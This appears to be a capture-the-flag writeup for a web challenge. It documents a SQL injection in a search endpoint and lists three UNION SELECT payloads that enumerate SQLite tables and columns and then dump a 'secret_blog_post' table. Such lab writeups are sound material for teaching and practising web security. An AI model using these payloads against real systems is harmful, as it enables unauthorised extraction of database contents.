# Challenge `Wow, it can't be more juicy than this!` writeup

- Vulnerability: SQL Injection (SQLi)
- Where: `/?search=` endpoint
- Impact: Allows an attacker to obtain sensitive information from the database
- NOTE: The attacker can use a SQL injection payload to extract the secret blog posts from the database.
## Steps to reproduce

1. Go to the register page
2. Create a new user with a random username and password
3. Go to the login page
4. Insert the login credentials
5. Click *Login*
6. In the search bar, insert the following payload
    ```sql
    ' UNION SELECT null, name, null FROM sqlite_master WHERE type='table' --
    ```
    to get the tables
7. In the search bar, insert the following payload
    ```sql
    ' UNION SELECT null, name, null FROM pragma_table_info('secret_blog_post') --
    ```
    to get the column names
8. In the search bar, insert the following payload
    ```sql
    ' UNION SELECT id, title, content FROM secret_blog_post --
    ```
    to get the blog posts
8. Search for a blog post with the title *Reminder*